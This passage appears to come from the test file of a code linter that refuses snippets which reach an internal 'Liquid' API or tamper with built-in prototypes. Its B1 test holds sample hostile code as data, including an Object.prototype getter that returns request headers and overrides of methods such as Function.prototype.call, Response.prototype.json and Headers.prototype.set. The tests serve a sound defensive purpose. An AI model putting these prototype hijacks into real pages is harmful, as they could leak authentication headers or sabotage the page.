  refused("ctx.api.get('/liquid/v1/changes')", /reach Liquid/, { ...o, liquidUrl: 'http://localhost:6141/liquid' });
});
t('B1: built-in prototypes are never changed (a page-wide getter could read Liquid\'s headers)', () => {
  for (const js of ["Object.defineProperty(Object.prototype, 'cache', { get() { return this.headers; } })", "Object.prototype.cache = 1", "Object.defineProperties(Array.prototype, {})", "Object.assign(EventTarget.prototype, { addEventListener() {} })",
    "Object.setPrototypeOf(document.body, {})", "HTMLElement.prototype.click = () => {}", "Element.prototype.setAttribute = null", "Node.prototype.appendChild.x = 1", "const p = Object.prototype; p.x = 1", "const p = Object.getPrototypeOf(document.body); p.click = 1",
    "Object.getPrototypeOf(el).focus = () => {}", "delete Function.prototype.call", "Response.prototype.json = null", "Headers.prototype.set = null", "ctx.log(HTMLElement.prototype[k])"]) refused(js, /prototype/);
  passes("const set = Object.getOwnPropertyDescriptor(HTMLInputElement.prototype, 'value').set; set.call(input, 'x'); Array.prototype.slice.call(list); [].concat(Array.prototype.map.call(nodes, (n) => n.id)); if (Object.getPrototypeOf(x) === Object.prototype) {}");
});

console.log(`change-lint: ${n} groups passed${process.exitCode ? ' (with failures)' : ''}`);
